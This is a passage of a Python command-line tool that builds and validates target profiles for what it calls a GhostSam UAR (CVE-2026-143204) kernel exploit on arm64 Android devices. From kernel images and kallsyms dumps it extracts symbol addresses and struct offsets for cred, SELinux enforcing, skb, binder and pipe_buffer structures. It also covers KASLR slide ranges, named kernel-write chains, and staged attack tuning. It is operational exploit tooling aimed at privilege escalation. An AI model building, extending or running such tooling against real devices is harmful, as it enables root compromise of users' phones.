            smin & (align - 1) or smax & (align - 1)):
        raise ProfileError("inconsistent slide window")
    if vals["heap_va_min"] >= vals["heap_va_max"]:
        raise ProfileError("inconsistent heap_va window")

    for key, name, required, _fb in PROFILE_SYMBOLS:
        if required:
            _check_va_range(key, name, vals[key])
        elif vals[key] != 0 and not (
                KERNEL_VA_MIN <= vals[key] <= KERNEL_VA_MAX):
            raise ProfileError(
                f"symbol {name} for {key} = 0x{vals[key]:x} is outside the "
                "arm64 kernel VA range")

    for key in REQUIRED_NONZERO_OFFSETS:
        if vals[key] == 0:
            raise ProfileError(f"required offset {key} is zero")
    for key in ZERO_OK_OFFSETS:
        if key not in vals:
            raise ProfileError(f"missing offset {key}")

    if vals["skb_users_off"] != vals["skb_truesize_off"] + 4:
        raise ProfileError("skb_users_off must equal skb_truesize_off+4")
    if (vals["fclones_skb2_off"] < vals["txopt_size"] or
            vals["fclones_ref_off"] < vals["txopt_size"]):
        raise ProfileError("fclones offsets below txopt_size")
    balign = vals["binder_obj_align"]
    if balign == 0 or balign & (balign - 1):
        raise ProfileError(f"bad binder_obj_align {balign}")
    if (vals["pipe_buffer_size"] == 0 or
            vals["pipe_buffer_ops_off"] + 8 > vals["pipe_buffer_size"]):
        raise ProfileError("bad pipe_buffer geometry")
    chain = profile.get("chain", "")
    if chain and chain not in ("txopt-sock-ofree", "umh-61821"):
        raise ProfileError(f"unsupported profile chain: {chain}")
    if chain == "umh-61821":
        if vals["leak_use_vmsplice"] != 1:
            raise ProfileError("umh-61821 requires leak_use_vmsplice=1")
        sps = vals["struct_page_size"]
        if sps < 32 or sps & (sps - 1):
            raise ProfileError(f"bad struct_page_size {sps}")
        if (vals["vmemmap_start"] >= vals["vmemmap_end"] or
                vals["vmemmap_start"] & (page - 1) or
                vals["vmemmap_end"] & (page - 1) or
                vals["page_offset"] == 0 or
                vals["page_offset"] & (page - 1)):
            raise ProfileError("bad umh-61821 page geometry")
        for key in (
                "sym_user_page_pipe_buf_ops", "sym_sock_rmem_free",
                "sym_sock_wfree", "sym_sock_def_wakeup",
                "sym_aio_poll_wake",
                "sym_call_usermodehelper_exec_work"):
            if vals[key] == 0:
                raise ProfileError(f"umh-61821 requires {key}")
        fclone_span = (vals["fclones_ref_off"] -
                       vals["fclones_skb2_off"])
        if fclone_span <= 0:
            raise ProfileError("bad umh-61821 fclone geometry")
        for key, width in (
                ("skb_sk_off", 8), ("skb_destructor_off", 8),
                ("skb_fclone_byte_off", 1), ("skb_truesize_off", 4),
                ("skb_users_off", 4), ("skb_refdst_off", 8),
                ("skb_nfct_off", 8), ("skb_active_extensions_off", 1),
                ("skb_head_off", 8)):
            if vals[key] + width > fclone_span:
                raise ProfileError(
                    f"umh-61821 {key} exceeds fclone span")
        for key, width in (
                ("sk_rmem_alloc_off", 4), ("sk_wmem_alloc_off", 4),
                ("sk_flags_off", 8), ("sk_wq_off", 8),
                ("sk_write_space_off", 8)):
            if vals[key] + width > page:
                raise ProfileError(f"umh-61821 {key} exceeds page size")
        if (vals["poll_work_sched_back"] == 0 or
                vals["poll_work_sched_back"] >= page or
                vals["poll_work_delta"] == 0 or
                vals["wait_func_off"] + 8 >
                    vals["wait_entry_off"] or
                vals["wait_entry_off"] + 16 >
                    vals["poll_work_delta"] or
                vals["poll_work_delta"] + vals["sub_wait_off"] + 8 >
                    page or
                vals["work_func_off"] + 8 >
                    vals["sub_complete_off"] or
                vals["sub_complete_off"] + 8 >
                    vals["sub_wait_off"] or
                vals["sub_wait_off"] + 8 > page or
                vals["completion_task_list_off"] + 16 > page or
                vals["socket_wq_head_off"] + 16 > page):
            raise ProfileError("bad umh-61821 layout offsets")
    if any(vals[key] for key in (
            "fast_stage_a_map", "fast_stage_a_spec",
            "fast_stage_a_attempts")):
        if (chain != "umh-61821" or
                vals["fast_stage_a_attempts"] == 0 or
                vals["fast_stage_a_attempts"] > 32 or
                vals["fast_stage_a_map"] > 7 or
                vals["fast_stage_a_spec"] > 1):
            raise ProfileError("bad fast Stage A tuning")
    if any(vals[key] for key in (
            "fast_stage_b_spec", "fast_stage_c_spec",
            "fast_write_attempts")):
        if (chain != "umh-61821" or
                vals["fast_write_attempts"] == 0 or
                vals["fast_write_attempts"] > 32 or
                vals["fast_stage_b_spec"] >= 2 or
                vals["fast_stage_c_spec"] >= 1):
            raise ProfileError("bad fast write tuning")


def dump_profile(profile: dict) -> str:
    """Serialize a profile dict in deterministic key order.

    64-bit fields are emitted as hex strings (0x...), matching the flat
    JSON format of the reference profiles; small offsets stay decimal.
    """
    ordered = {}
    for key, _is_str in PROFILE_FIELDS:
        val = profile[key]
        if key in ULL_KEYS:
            val = hex(_num(profile, key))
        ordered[key] = val
    if "chain" in profile and profile["chain"]:
        ordered["chain"] = profile["chain"]
    return json.dumps(ordered, indent=4) + "\n"


# --------------------------------------------------------------------------
# CLI
# --------------------------------------------------------------------------

def _format_summary(kernel_path: str, kernel_meta: dict, summary: dict,
                    profile: dict, out_path: str | None) -> str:
    lines = []
    src = kernel_meta.get("source", "?")
    size = kernel_meta.get("kernel_size", 0)
    if kernel_meta.get("boot_version"):
        lines.append(
            f"kernel:   {kernel_path} (android boot v"
            f"{kernel_meta['boot_version']}, kernel at +0x"
            f"{kernel_meta['kernel_offset']:x}, {size} bytes)")
    else:
        lines.append(f"kernel:   {kernel_path} ({src}, {size} bytes)")
    lines.append(
        f"btf:      offset=0x{summary['btf_offset']:x} "
        f"types={summary['btf_types']}")
    lines.append(f"release:  {summary['release']}")
    if summary["release"] != summary["embedded_release"]:
        lines.append(f"embedded: {summary['embedded_release']} (overridden)")
    lines.append(
        f"target:   series={summary['series']} build={summary['build']} "
        f"label={summary['label']!r} verified={summary['verified']}")

    offs = summary["offsets"]
    lines.append("offsets:")
    for group, keys in (
        ("cred", ["cred_uid_off", "cred_euid_off", "cred_securebits_off",
                  "cred_cap_effective_off", "cred_cap_bset_off"]),
        ("selinux", ["selinux_enforcing_off"]),
        ("sock/tcp", ["sk_omem_alloc_off", "tcp_ooo_queue_off"]),
        ("trace", ["tracepoint_funcs_off", "module_notify_head_off"]),
        ("txopt", ["txopt_size"]),
        ("skb", ["skb_sk_off", "skb_destructor_off", "skb_fclone_byte_off",
                 "skb_truesize_off", "skb_users_off"]),
        ("fclones", ["fclones_skb2_off", "fclones_ref_off"]),
        ("binder", ["binder_pid_off", "binder_cred_off", "binder_self_off",
                    "binder_obj_align"]),
        ("pipe", ["pipe_buffer_size", "pipe_buffer_ops_off"]),
    ):
        vals = " ".join(f"{k}={offs[k]}" for k in keys)
        lines.append(f"  {group:<8} {vals}")
    ref = summary.get("reference", {})
    if ref:
        lines.append("  reference " + " ".join(
            f"{k}=0x{v:x}" for k, v in ref.items()))

    lines.append("symbols:")
    for key, val in summary["symbols"].items():
        name = summary["symbol_names"].get(key, "?")
        if val:
            lines.append(f"  {key:<36} 0x{val:x}  ({name})")
        else:
            lines.append(f"  {key:<36} 0  (optional '{name}' missing)")
    lines.append("aux symbols:")
    for name, val in summary["extra_symbols"].items():
        lines.append(f"  {name:<36} 0x{val:x}")
    for name, val in summary["extra_optional_symbols"].items():
        if val:
            lines.append(f"  {name:<36} 0x{val:x}  (optional)")
        else:
            lines.append(f"  {name:<36} 0  (optional, missing)")
    lines.append("validation: OK")
    if out_path:
        lines.append(f"wrote:    {out_path}")
    return "\n".join(lines)


def build_profile_from_files(kernel_path: str | Path,
                             kallsyms_path: str | Path, *, series: str,
                             label: str, build: str,
                             release: str | None = None,
                             allow_mismatch: bool = False,
                             verified: bool = False,
                             chain: str = "",
                             slide_align: int | None = None,
                             slide_min: int | None = None,
                             slide_max: int | None = None,
                             vmemmap_start: int = 0,
                             vmemmap_end: int = 0,
                             page_offset: int = 0,
                             fast_stage_a_map: int = 0,
                             fast_stage_a_spec: int = 0,
                             fast_stage_a_attempts: int = 0,
                             fast_stage_b_spec: int = 0,
                             fast_stage_c_spec: int = 0,
                             fast_write_attempts: int = 0) -> tuple[dict, dict, dict]:
    kernel, meta = load_kernel(kernel_path)
    embedded = extract_release(kernel)
    btf = load_btf(kernel)
    syms = parse_kallsyms(Path(kallsyms_path).read_text(
        encoding="utf-8", errors="replace"))
    profile, summary = build_profile(
        btf, syms, series=series, label=label, build=build,
        release=release, embedded_release=embedded,
        allow_mismatch=allow_mismatch, verified=verified, chain=chain,
        slide_align=slide_align, slide_min=slide_min, slide_max=slide_max,
        vmemmap_start=vmemmap_start, vmemmap_end=vmemmap_end,
        page_offset=page_offset, fast_stage_a_map=fast_stage_a_map,
        fast_stage_a_spec=fast_stage_a_spec,
        fast_stage_a_attempts=fast_stage_a_attempts,
        fast_stage_b_spec=fast_stage_b_spec,
        fast_stage_c_spec=fast_stage_c_spec,
        fast_write_attempts=fast_write_attempts)
    return profile, summary, meta


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(
        description="Build a GhostSam UAR (CVE-2026-143204) kernel profile "
                    "from an arm64 kernel image and kallsyms dump.")
    ap.add_argument("--kernel", required=True,
                    help="raw kernel Image, vmlinux, or Android boot v3/v4 img")
    ap.add_argument("--kallsyms", required=True,
                    help="kallsyms dump (name 0xaddr per line)")
    ap.add_argument("--series", required=True, help="GhostSam series (s26, ...)")
    ap.add_argument("--label", required=True, help="human-readable target label")
    ap.add_argument("--build", required=True, help="build id (e.g. S948USQU6ZZKU)")
    ap.add_argument("--release", default=None,
                    help="override kernel release (default: embedded version)")
    ap.add_argument("--allow-mismatch", action="store_true",
                    help="allow --release to differ from the embedded version")
    ap.add_argument("--verified", action="store_true",
                    help="mark verified=1 (only with real device evidence)")
    ap.add_argument("--chain", default="",
                    choices=("", "txopt-sock-ofree", "umh-61821"),
                    help="kernel write chain (default: legacy empty chain)")
    ap.add_argument("--slide-align", type=lambda v: int(v, 0), default=None,
                    help="KASLR slide alignment (default: legacy constant)")
    ap.add_argument("--slide-min", type=lambda v: int(v, 0), default=None,
                    help="minimum KASLR slide (default: legacy constant)")
    ap.add_argument("--slide-max", type=lambda v: int(v, 0), default=None,
                    help="exclusive maximum KASLR slide")
    ap.add_argument("--vmemmap-start", type=lambda v: int(v, 0), default=0,
                    help="arm64 vmemmap start (required for umh-61821)")
    ap.add_argument("--vmemmap-end", type=lambda v: int(v, 0), default=0,
                    help="arm64 vmemmap end (required for umh-61821)")
    ap.add_argument("--page-offset", type=lambda v: int(v, 0), default=0,
                    help="arm64 direct-map page_offset (required for umh-61821)")
    ap.add_argument("--fast-stage-a-map", type=lambda v: int(v, 0), default=0,
                    help="priority Stage A CPU-map index (0..7)")
    ap.add_argument("--fast-stage-a-spec", type=lambda v: int(v, 0), default=0,
                    help="priority Stage A timing-spec start index (0..1)")
    ap.add_argument("--fast-stage-a-attempts", type=lambda v: int(v, 0),
                    default=0,
                    help="priority Stage A attempts before the full sweep (0 disables)")
    ap.add_argument("--fast-stage-b-spec", type=lambda v: int(v, 0),
                    default=0, help="priority Stage B write-spec start index")
    ap.add_argument("--fast-stage-c-spec", type=lambda v: int(v, 0),
                    default=0, help="priority Stage C write-spec start index")
    ap.add_argument("--fast-write-attempts", type=lambda v: int(v, 0),
                    default=0,
                    help="priority Stage B/C attempts before their full sweep (0 disables)")
    ap.add_argument("--out", default=None, help="write profile JSON to PATH")
    args = ap.parse_args(argv)

    try:
        kernel, meta = load_kernel(args.kernel)
        embedded = extract_release(kernel)
        kallsyms_text = Path(args.kallsyms).read_text(
            encoding="utf-8", errors="replace")
        btf = load_btf(kernel)
        syms = parse_kallsyms(kallsyms_text)
        profile, summary = build_profile(
            btf, syms, series=args.series, label=args.label,
            build=args.build, release=args.release,
            embedded_release=embedded, allow_mismatch=args.allow_mismatch,
            verified=args.verified, chain=args.chain,
            slide_align=args.slide_align, slide_min=args.slide_min,
            slide_max=args.slide_max, vmemmap_start=args.vmemmap_start,
            vmemmap_end=args.vmemmap_end, page_offset=args.page_offset,
            fast_stage_a_map=args.fast_stage_a_map,
            fast_stage_a_spec=args.fast_stage_a_spec,
            fast_stage_a_attempts=args.fast_stage_a_attempts,
            fast_stage_b_spec=args.fast_stage_b_spec,
            fast_stage_c_spec=args.fast_stage_c_spec,
            fast_write_attempts=args.fast_write_attempts)
        text = dump_profile(profile)
        # Round-trip through JSON to guarantee the emitted file parses back.
        parsed = json.loads(text)
        validate_profile(parsed)
    except (ProfileError, OSError) as exc:
        print(f"uar_profile: error: {exc}", file=sys.stderr)
        return 1

    if args.out:
        out = Path(args.out)
        out.parent.mkdir(parents=True, exist_ok=True)
        out.write_text(text, encoding="utf-8", newline="\n")

    print(_format_summary(args.kernel, meta, summary, profile, args.out))
    return 0


if __name__ == "__main__":
    sys.exit(main())
